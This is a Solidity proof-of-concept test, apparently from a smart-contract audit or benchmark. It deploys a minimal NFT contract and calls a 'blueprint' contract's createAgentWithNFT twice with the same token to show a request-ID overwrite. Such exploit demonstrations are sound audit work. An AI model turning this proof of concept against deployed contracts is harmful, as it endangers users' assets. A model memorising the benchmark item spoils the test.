// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract SimpleNFT_205_L05_r1 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 id) external {
        ownerOf[id] = to;
    }
}

contract Exploit_205_L05_r1 is ExhibitHarness {
    SimpleNFT_205_L05_r1 private nft;
    address private victim = address(0xBEEF);
    uint256 private constant TOKEN_ID = 1;
    string private constant PROPOSAL = "proposal";
    string private constant URL1 = "https://a.example";
    string private constant URL2 = "https://b.example";

    function _setup() private {
        nft = new SimpleNFT_205_L05_r1();
        nft.mint(victim, TOKEN_ID);
        blueprint.setNFTContractAddress(address(nft));
    }

    function exploit() internal override {
        _setup();

        _victim(victim);
        _attacker(address(0xA11CE));
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_victim_mistake", 1);

        vm.prank(victim);
        bytes32 req1 = blueprint.createAgentWithNFT(projectId, PROPOSAL, address(0), URL1, TOKEN_ID);

        bool secondOk;
        vm.prank(victim);
        try blueprint.createAgentWithNFT(projectId, PROPOSAL, address(0), URL2, TOKEN_ID) returns (bytes32 req2) {
            secondOk = true;
            assertEq(req2, req1, "requestID not overwritten");
        } catch {
            secondOk = false;
        }

        assertTrue(secondOk, "second createAgentWithNFT reverted; overwrite not demonstrated");
    }
}
